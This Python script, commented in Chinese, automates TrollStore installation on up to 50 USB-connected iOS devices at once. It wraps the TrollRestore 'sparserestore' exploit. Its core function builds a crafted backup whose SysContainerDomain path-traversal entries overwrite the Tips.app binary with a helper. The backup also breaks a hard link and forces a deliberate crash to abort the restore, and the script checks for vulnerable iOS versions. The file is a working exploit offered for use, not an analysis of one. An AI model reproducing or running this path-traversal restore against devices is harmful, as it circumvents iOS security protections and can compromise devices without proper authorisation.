#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
trollstore_bulk.py — 50 台 iOS 设备批量安装 TrollStore（TrollRestore 批量版）

基于 JJTech0130/TrollRestore 的漏洞利用逻辑（sparserestore），相对官方 trollstore.py
做了 5 点改造，专用于 HUB 多机批量部署：

  1. 去掉 click.prompt 交互输入：宿主系统 App 固定 Tips.app（可在 CSV 中逐台覆盖）
  2. PersistenceHelper_Embedded 提前下载一次到本地缓存，50 台复用，不重复联网
  3. 通过 create_using_usbmux(serial=udid) 精准定向设备，支持 4~8 台并发且不串台
  4. CSV 台账记录每台状态，支持断点续跑、失败重试与人工阶段确认
  5. 不依赖已在新版 pymobiledevice3 中被移除的 cli_common.Command

依赖安装：
    python3 -m pip install pymobiledevice3 requests
    （sparserestore 已随本脚本放在同目录，无需额外 clone TrollRestore）

典型用法：
    python3 trollstore_bulk.py prepare                 # 下载 Helper + 生成设备台账
    python3 trollstore_bulk.py run --workers 4          # 批量执行替换并重启
    python3 trollstore_bulk.py status                   # 查看台账进度
    python3 trollstore_bulk.py mark --udid XXXX --stage done   # 人工点完后标记完成

人工收尾（脚本无法代点，每台必做）：
    重启后打开 Tips -> Install TrollStore
    TrollStore -> Settings -> Install Persistence Helper -> 选 Tips
"""

from __future__ import annotations

import argparse
import asyncio
import csv
import inspect
import os
import sys
import threading
import time
import traceback
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from pathlib import Path
from tempfile import TemporaryDirectory
from typing import Any, Optional

import requests
from packaging.version import parse as parse_version
from pymobiledevice3.exceptions import PyMobileDevice3Exception
from pymobiledevice3.lockdown import create_using_usbmux
from pymobiledevice3.services.diagnostics import DiagnosticsService
from pymobiledevice3.services.installation_proxy import InstallationProxyService
from pymobiledevice3.services.mobilebackup2 import Mobilebackup2Service
from pymobiledevice3 import usbmux

# 允许从任意工作目录运行，都能找到同目录的 sparserestore
BASE_DIR = Path(__file__).resolve().parent
if str(BASE_DIR) not in sys.path:
    sys.path.insert(0, str(BASE_DIR))

from sparserestore import backup as sparse_backup  # noqa: E402

# ---------------------------------------------------------------------------
# 常量配置
# ---------------------------------------------------------------------------

# PyInstaller 打包成 exe 后 __file__ 指向临时解压目录，不能用来存台账/缓存。
# Windows GUI 启动时把 TTK_DEPLOY_DIR 设为 exe 所在目录，实现持久化；
# 直接跑 Python 脚本时未设置该变量，退回到脚本所在目录（与 Mac 版行为一致）。
DATA_DIR = Path(os.environ.get("TTK_DEPLOY_DIR") or str(BASE_DIR))

# TrollStore 官方发布页上的嵌入式 Helper（替换进 Tips.app 的可执行文件）
HELPER_URL = "https://github.com/opa334/TrollStore/releases/latest/download/PersistenceHelper_Embedded"
HELPER_FILE = DATA_DIR / "PersistenceHelper_Embedded"

# 设备台账：每行一台手机，是批量部署唯一可追溯的依据
LEDGER_FILE = DATA_DIR / "devices.csv"
LEDGER_FIELDS = ["udid", "label", "host_app", "stage", "error", "updated_at"]

# 台账阶段：
#   pending  = 待执行替换
#   restored = 已替换 Tips 二进制并重启，等待人工点 Install TrollStore + Persistence Helper
#   failed   = 执行失败，可通过 --retry-failed 重跑
#   done     = 人工确认 TrollStore 与 Persistence Helper 均已装好
STAGE_PENDING = "pending"
STAGE_RESTORED = "restored"
STAGE_FAILED = "failed"
STAGE_DONE = "done"

# 默认宿主系统 App：可删除并重新下载的 Apple 自带 App，50 台统一用 Tips
DEFAULT_HOST_APP = "Tips.app"

# 等待手机点「信任此电脑」的最长时间（秒）。
# 不设超时的话，未解锁/未信任的设备会让 create_using_usbmux 永久阻塞，拖死整批。
DEFAULT_PAIR_TIMEOUT = 8.0

# 可替换系统 App 必须位于此目录树下（官方校验，防止误改只读系统分区）
REMOVABLE_APP_ROOT = "/private/var/containers/Bundle/Application"

# 并发写台账用的全局锁（每台一个线程，避免 CSV 被交叉写坏）
LEDGER_LOCK = threading.Lock()

# 设备类型 -> 系统显示名，仅用于日志可读性
OS_NAMES = {
    "iPhone": "iOS",
    "iPad": "iPadOS",
    "iPod": "iOS",
    "AppleTV": "tvOS",
    "Watch": "watchOS",
    "AudioAccessory": "HomePod Software Version",
    "RealityDevice": "visionOS",
}


# ---------------------------------------------------------------------------
# 台账读写（原子替换 + 加锁，保证并发安全）
# ---------------------------------------------------------------------------

def now_str() -> str:
    """统一时间戳格式，便于按时间排序排查失败设备。"""
    return datetime.now().strftime("%Y-%m-%d %H:%M:%S")


def read_ledger() -> list[dict[str, str]]:
    """读取 CSV 台账；文件不存在时返回空列表。"""
    if not LEDGER_FILE.exists():
        return []
    with LEDGER_FILE.open("r", encoding="utf-8-sig", newline="") as f:
        return list(csv.DictReader(f))


def write_ledger(rows: list[dict[str, str]]) -> None:
    """原子写回 CSV：先写临时文件再 os.replace，避免中途异常留下半截文件。"""
    tmp = LEDGER_FILE.with_suffix(".csv.tmp")
    with tmp.open("w", encoding="utf-8", newline="") as f:
        writer = csv.DictWriter(f, fieldnames=LEDGER_FIELDS, extrasaction="ignore")
        writer.writeheader()
        for row in rows:
            writer.writerow({k: row.get(k, "") for k in LEDGER_FIELDS})
    os.replace(tmp, LEDGER_FILE)


def update_row(udid: str, **changes: str) -> None:
    """在锁内更新单台设备的台账字段，不会覆盖其他线程的修改。"""
    with LEDGER_LOCK:
        rows = read_ledger()
        hit = False
        for row in rows:
            if row.get("udid", "").strip().lower() == udid.strip().lower():
                row.update(changes)
                row["updated_at"] = now_str()
                hit = True
                break
        if not hit:
            new_row = {k: "" for k in LEDGER_FIELDS}
            new_row["udid"] = udid
            new_row.update(changes)
            new_row["updated_at"] = now_str()
            rows.append(new_row)
        write_ledger(rows)


# ---------------------------------------------------------------------------
# USB 设备发现与版本兼容性
# ---------------------------------------------------------------------------

async def maybe_await(value: Any) -> Any:
    """
    同时兼容新版（async）与旧版（sync）pymobiledevice3：
    如果返回值是 awaitable 就 await，否则原样返回。
    """
    if inspect.isawaitable(value):
        return await value
    return value


async def open_service(service: Any) -> Any:
    """兼容 async with 与 with 两种服务上下文协议。"""
    if hasattr(service, "__aenter__"):
        return await service.__aenter__()
    return service.__enter__()


async def close_service(service: Any, exc_type: Any = None) -> None:
    """与 open_service 配对退出。"""
    if hasattr(service, "__aexit__"):
        await service.__aexit__(exc_type, None, None)
    else:
        service.__exit__(exc_type, None, None)


def list_usb_devices() -> list[Any]:
    """
    获取当前 USB 连接的设备列表（来自 usbmuxd）。
    新版 pymobiledevice3 的 usbmux.list_devices() 是协程，这里统一同步封装。
    """
    fn = getattr(usbmux, "list_devices", None) or getattr(usbmux, "list_usb_devices")
    result = fn()
    if inspect.isawaitable(result):
        result = asyncio.run(result)
    # 只保留 USB 连接，避免网络配对设备混入批量列表
    return [d for d in result if getattr(d, "is_usb", True) or
            (isinstance(d, dict) and str(d.get("ConnectionType", "USB")).upper() == "USB")]


def udid_of(device: Any) -> str:
    """兼容 dict（旧版）与 MuxDevice 对象（新版）的 UDID 提取。"""
    if isinstance(device, dict):
        return str(device.get("UniqueDeviceID") or device.get("serial") or device.get("identifier") or "")
    return str(getattr(device, "serial", "") or "")


def field_of(device: Any, name: str, default: str = "") -> str:
    """从 dict 或 MuxDevice 读取设备信息字段。"""
    if isinstance(device, dict):
        return str(device.get(name, default))
    return str(getattr(device, name, default))


def is_supported_version(device_class: str, build: str, version_str: str) -> tuple[bool, str]:
    """
    与 TrollRestore 官方完全一致的受支持版本判断：
      iOS/iPadOS 15.0 ~ 16.7 RC(20H18) 以及 17.0
    16.7 正式版（build != 20H18）与 16.7.1~16.7.x 不支持。
    """
    try:
        version = parse_version(version_str)
    except Exception:
        return False, "无法解析系统版本"
    ok = (
        version >= parse_version("15.0")
        and version <= parse_version("17.0")
        and not (parse_version("16.7") < version < parse_version("17.0"))
        and not (version == parse_version("16.7") and build != "20H18")
    )
    os_name = (OS_NAMES.get(device_class, "") + " ").strip()
    label = f"{os_name} {version_str} ({build})".strip()
    return ok, label


def ensure_helper(force: bool = False) -> bytes:
    """
    获取 PersistenceHelper_Embedded：优先读本地缓存，缺失或 force 时下载一次。
    50 台共用同一份二进制，避免 50 次请求 GitHub 被限流或中途断网。
    """
    if HELPER_FILE.exists() and HELPER_FILE.stat().st_size > 1024 and not force:
        data = HELPER_FILE.read_bytes()
        print(f"[helper] 使用本地缓存: {HELPER_FILE} ({len(data)} bytes)")
        return data

    print(f"[helper] 下载: {HELPER_URL}")
    resp = requests.get(HELPER_URL, timeout=60)
    resp.raise_for_status()
    data = resp.content
    if len(data) <= 1024:
        raise RuntimeError(f"下载的 Helper 异常偏小（{len(data)} bytes），可能不是有效二进制")
    tmp = HELPER_FILE.with_suffix(".tmp")
    tmp.write_bytes(data)
    os.replace(tmp, HELPER_FILE)
    print(f"[helper] 已缓存: {HELPER_FILE} ({len(data)} bytes)")
    return data


# ---------------------------------------------------------------------------
# 核心漏洞利用逻辑（与官方 trollstore.py 等价，但绑定指定 UDID，线程安全）
# ---------------------------------------------------------------------------

async def locate_host_app(lockdown: Any, app_name: str) -> tuple[str, str]:
    """
    在目标设备的系统 App 列表中定位宿主 App。
    返回 (app_uuid, app_name)，例如 ("A1B2C3D4-...", "Tips.app")。
    """
    if not app_name.endswith(".app"):
        app_name += ".app"

    apps = await maybe_await(
        InstallationProxyService(lockdown).get_apps(
            application_type="System", calculate_sizes=False
        )
    )
    app_path: Optional[Path] = None
    for value in apps.values():
        if isinstance(value, dict) and "Path" in value:
            candidate = Path(value["Path"])
            if candidate.name.lower() == app_name.lower():
                app_path = candidate
                app_name = candidate.name
                break

    if not app_path:
        raise RuntimeError(f"找不到系统 App '{app_name}'，请确认该 App 未被删除")
    if Path(REMOVABLE_APP_ROOT) not in app_path.parents:
        raise RuntimeError(f"'{app_name}' 不是可移除系统 App（不在 {REMOVABLE_APP_ROOT} 下）")

    return app_path.parent.name, app_name


def build_helper_backup(helper_contents: bytes, app_uuid: str, app_name: str) -> sparse_backup.Backup:
    """
    构造稀疏备份：把 Helper 放到 Library/Preferences/temp，并通过
    SysContainerDomain- 路径穿越把 Tips 主二进制替换成空文件 + 触发故意崩溃。
    路径、owner/group、inode 均与官方 trollstore.py 保持一致，不可随意改动。
    """
    app_basename = app_name.split(".")[0]
    return sparse_backup.Backup(
        files=[
            sparse_backup.Directory("", "RootDomain"),
            sparse_backup.Directory("Library", "RootDomain"),
            sparse_backup.Directory("Library/Preferences", "RootDomain"),
            sparse_backup.ConcreteFile(
                "Library/Preferences/temp", "RootDomain",
                owner=33, group=33, contents=helper_contents, inode=0,
            ),
            sparse_backup.Directory(
                "",
                f"SysContainerDomain-../../../../../../../../var/backup"
                f"/var/containers/Bundle/Application/{app_uuid}/{app_name}",
                owner=33, group=33,
            ),
            sparse_backup.ConcreteFile(
                "",
                f"SysContainerDomain-../../../../../../../../var/backup"
                f"/var/containers/Bundle/Application/{app_uuid}/{app_name}/{app_basename}",
                owner=33, group=33, contents=b"", inode=0,
            ),
            sparse_backup.ConcreteFile(
                "",
                "SysContainerDomain-../../../../../../../../var/.backup.i"
                "/var/root/Library/Preferences/temp",
                owner=501, group=501, contents=b"",
            ),  # 断开硬链接
            sparse_backup.ConcreteFile(
                "", "SysContainerDomain-../../../../../../../.." + "/crash_on_purpose",
                contents=b"",
            ),  # 故意崩溃，使 restore 不真正完成
        ]
    )


async def perform_restore_for_lockdown(back: sparse_backup.Backup, lockdown: Any) -> None:
    """
    与 sparserestore.perform_restore 等价，但使用调用方传入的 lockdown 连接。
    这样每台设备走自己的 USB 连接，多线程并发时不会争抢「第一台设备」。
    """
    with TemporaryDirectory() as backup_dir:
        back.write_to_directory(Path(backup_dir))
        mb = Mobilebackup2Service(lockdown)
        await open_service(mb)
        try:
            await maybe_await(
                mb.restore(backup_dir, system=True, reboot=False, copy=False, source=".")
            )
        finally:
            await close_service(mb)


async def _async_install(
    udid: str,
    helper_contents: bytes,
    host_app: str,
    dry_run: bool = False,
    pair_timeout: float = DEFAULT_PAIR_TIMEOUT,
) -> str:
    """单台设备的异步执行体。"""
    try:
        lockdown = await maybe_await(
            create_using_usbmux(serial=udid, pair_timeout=pair_timeout)
        )
    except Exception as e:
        if "Trust dialog" in str(e) or "PairingDialogResponsePending" in type(e).__name__:
            raise RuntimeError("未建立信任：请解锁手机并点「信任此电脑」后重试") from e
        raise
    device_class = await maybe_await(lockdown.get_value(key="DeviceClass"))
    build = await maybe_await(lockdown.get_value(key="BuildVersion"))
    version = str(lockdown.product_version)
    ok, ver_label = is_supported_version(str(device_class), str(build), version)
    if not ok:
        raise RuntimeError(f"系统版本不支持: {ver_label}（仅支持 15.0~16.7 RC / 17.0）")

    app_uuid, app_name = await locate_host_app(lockdown, host_app)
    print(f"  [{udid[:8]}] {ver_label} | 宿主 {app_name} (UUID: {app_uuid})")

    if dry_run:
        return STAGE_RESTORED

    back = build_helper_backup(helper_contents, app_uuid, app_name)
    try:
        await perform_restore_for_lockdown(back, lockdown)
    except PyMobileDevice3Exception as e:
        msg = str(e)
        if "crash_on_purpose" in msg:
            # 官方设计：故意触发崩溃来中断 restore，属于预期成功
            pass
        elif "Find My" in msg:
            raise RuntimeError("需先关闭「查找我的 iPhone」再重试") from e
        else:
            raise

    # 替换已落盘，发起重启；重启后 USB 会短暂掉线，属正常现象
    try:
        diagnostics = DiagnosticsService(lockdown)
        await open_service(diagnostics)
        try:
            await maybe_await(diagnostics.restart())
        finally:
            await close_service(diagnostics)
    except Exception as e:
        # 替换本身已完成，重启失败只做告警，让人工确认即可，不判为失败
        print(f"  [{udid[:8]}] 重启调用异常（请人工确认是否重启）: {e}")

    return STAGE_RESTORED


def install_trollstore_on_device(
    udid: str,
    helper_contents: bytes,
    host_app: str,
    dry_run: bool = False,
    pair_timeout: float = DEFAULT_PAIR_TIMEOUT,
) -> str:
    """
    对单台设备执行：版本检查 -> 定位宿主 App -> 稀疏备份还原 -> 重启。
    每个工作线程有独立事件循环，因此可安全并发。
    """
    return asyncio.run(_async_install(udid, helper_contents, host_app, dry_run, pair_timeout))


# ---------------------------------------------------------------------------
# 子命令实现
# ---------------------------------------------------------------------------

def cmd_prepare(args: argparse.Namespace) -> int:
    """准备阶段：缓存 Helper、生成/补全设备台账 CSV。"""
    ensure_helper(force=args.redownload)

    usb_devices = list_usb_devices()
    if not usb_devices:
        print("[warn] 当前未检测到 USB 设备，台账未自动补全；可手工编辑 devices.csv")
        if not LEDGER_FILE.exists():
            write_ledger([{k: "" for k in LEDGER_FIELDS}])
        return 0

    with LEDGER_LOCK:
        rows = read_ledger()
        existing = {r.get("udid", "").strip().lower() for r in rows}
        added = 0
        for dev in usb_devices:
            udid = udid_of(dev)
            if not udid or udid.lower() in existing:
                continue
            # usbmux 只提供 UDID/连接类型；系统版本在 run --dry-run 阶段逐台核实，
            # 避免 prepare 阶段为 50 台逐一建立 lockdown 连接（慢且可能弹信任框）
            label = field_of(dev, "DeviceName", "")
            rows.append({
                "udid": udid,
                "label": label,
                "host_app": DEFAULT_HOST_APP,
                "stage": STAGE_PENDING,
                "error": "",
                "updated_at": now_str(),
            })
            existing.add(udid.lower())
            added += 1
            print(f"[device] {udid} | {label or 'USB 设备'}")
        if not rows or added:
            write_ledger(rows)

    print(f"[ok] 台账: {LEDGER_FILE}（新增 {added} 台，总计 {len(read_ledger())} 台）")
    return 0


def cmd_run(args: argparse.Namespace) -> int:
    """批量执行：按 UDID 从 USB 设备中找到目标，并发跑替换。"""
    helper_contents = ensure_helper()
    rows = read_ledger()
    if not rows:
        print("[error] 台账为空，请先运行: python3 trollstore_bulk.py prepare")
        return 1

    # 确定待处理设备集合
    wanted_udids = {u.strip().lower() for u in args.udid} if args.udid else None
    only = args.only
    if args.retry_failed:
        only = STAGE_FAILED

    targets: list[dict[str, str]] = []
    for row in rows:
        udid = row.get("udid", "").strip()
        if not udid:
            continue
        if wanted_udids and udid.lower() not in wanted_udids:
            continue
        if only == "all":
            pass
        elif only == "pending_failed":
            if row.get("stage") not in (STAGE_PENDING, STAGE_FAILED):
                continue
        elif row.get("stage") != only:
            continue
        targets.append(row)

    if not targets:
        print("[info] 没有符合条件的待处理设备")
        return 0

    # 建立当前 USB 连接设备的 UDID 索引
    usb_map = {udid_of(d).lower(): d for d in list_usb_devices() if udid_of(d)}
    print(f"[run] 待处理 {len(targets)} 台 | USB 在线 {len(usb_map)} 台 | 并发 {args.workers} | dry_run={args.dry_run}")

    def worker(row: dict[str, str]) -> tuple[str, bool, str]:
        udid = row["udid"].strip()
        short = udid[:8]
        host_app = (row.get("host_app") or DEFAULT_HOST_APP).strip()
        try:
            if udid.lower() not in usb_map:
                raise RuntimeError("设备未通过 USB 连接（或 usbmuxd 未识别）")
            print(f"[{short}] 开始处理 ...")
            stage = install_trollstore_on_device(
                udid, helper_contents, host_app,
                dry_run=args.dry_run, pair_timeout=args.pair_timeout,
            )
            update_row(udid, stage=stage, error="")
            print(f"[{short}] ✓ 已完成替换并重启，等待人工点 Install TrollStore + Persistence Helper")
            return udid, True, ""
        except Exception as e:
            reason = str(e).strip() or e.__class__.__name__
            if args.verbose:
                reason += "\n" + traceback.format_exc()
            update_row(udid, stage=STAGE_FAILED, error=reason[:500])
            print(f"[{short}] ✗ 失败: {reason}")
            return udid, False, reason

    ok_cnt = fail_cnt = 0
    with ThreadPoolExecutor(max_workers=max(1, args.workers)) as pool:
        futures = [pool.submit(worker, r) for r in targets]
        for fut in as_completed(futures):
            _, ok, _ = fut.result()
            if ok:
                ok_cnt += 1
            else:
                fail_cnt += 1

    print(f"[done] 成功 {ok_cnt} 台，失败 {fail_cnt} 台")
    if fail_cnt:
        print("       失败明细见台账 error 列；修好后运行: python3 trollstore_bulk.py run --retry-failed")
    return 0 if fail_cnt == 0 else 2


def cmd_status(args: argparse.Namespace) -> int:
    """输出台账汇总，便于一批一批推进人工点击。"""
    rows = read_ledger()
    if not rows:
        print("[info] 台账为空")
        return 0
    counts: dict[str, int] = {}
    for r in rows:
        st = r.get("stage") or STAGE_PENDING
        counts[st] = counts.get(st, 0) + 1
    print(f"台账总计 {len(rows)} 台：" + " | ".join(f"{k}={v}" for k, v in sorted(counts.items())))
    print(f"{'UDID':<40} {'阶段':<10} {'宿主':<12} {'备注'}")
    print("-" * 100)
    for r in rows:
        print(f"{r.get('udid',''):<40} {r.get('stage',''):<10} "
              f"{r.get('host_app',''):<12} {r.get('error','')}")
    return 0


def cmd_mark(args: argparse.Namespace) -> int:
    """人工完成 Install TrollStore / Persistence Helper 后，手工推进阶段。"""
    udids = [u.strip() for u in args.udid if u.strip()]
    if not udids:
        print("[error] 至少指定一个 --udid")
        return 1
    for udid in udids:
        if args.stage == STAGE_DONE:
            update_row(udid, stage=args.stage, error="")
        else:
            update_row(udid, stage=args.stage)
        print(f"[ok] {udid} -> {args.stage}")
    return 0


# ---------------------------------------------------------------------------
# CLI 入口
# ---------------------------------------------------------------------------

def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        description="50 台 iOS 设备批量安装 TrollStore（TrollRestore 批量版）",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    sub = parser.add_subparsers(dest="cmd", required=True)

    p_prepare = sub.add_parser("prepare", help="下载 Helper 并生成/补全设备台账 CSV")
    p_prepare.add_argument("--redownload", action="store_true", help="强制重新下载 Helper")
    p_prepare.set_defaults(func=cmd_prepare)

    p_run = sub.add_parser("run", help="批量执行 Tips 替换并重启")
    p_run.add_argument("--udid", action="append", default=[], help="只处理指定 UDID，可重复传")
    p_run.add_argument("--only", default="pending_failed",
                       choices=["pending", "failed", "pending_failed", "restored", "done", "all"],
                       help="按台账阶段筛选（默认 pending_failed）")
    p_run.add_argument("--retry-failed", action="store_true", help="等价 --only failed")
    p_run.add_argument("--workers", type=int, default=4, help="并发数，建议 4~8（默认 4）")
    p_run.add_argument("--pair-timeout", type=float, default=DEFAULT_PAIR_TIMEOUT,
                       help=f"等待手机点「信任此电脑」的秒数（默认 {DEFAULT_PAIR_TIMEOUT}）")
    p_run.add_argument("--dry-run", action="store_true", help="只做版本/宿主检查，不执行替换与重启")
    p_run.add_argument("--verbose", action="store_true", help="失败时打印完整堆栈")
    p_run.set_defaults(func=cmd_run)

    p_status = sub.add_parser("status", help="查看台账汇总与失败明细")
    p_status.set_defaults(func=cmd_status)

    p_mark = sub.add_parser("mark", help="人工确认后更新台账阶段")
    p_mark.add_argument("--udid", action="append", required=True, help="设备 UDID，可重复传")
    p_mark.add_argument("--stage", required=True, choices=[STAGE_PENDING, STAGE_RESTORED, STAGE_FAILED, STAGE_DONE])
    p_mark.set_defaults(func=cmd_mark)

    return parser


def main() -> int:
    args = build_parser().parse_args()
    try:
        return args.func(args)
    except KeyboardInterrupt:
        print("\n[interrupted] 用户中断，已完成设备的台账已保存")
        return 130
    except Exception as e:
        print(f"[error] {e}")
        if getattr(args, "verbose", False):
            traceback.print_exc()
        return 1


if __name__ == "__main__":
    sys.exit(main())
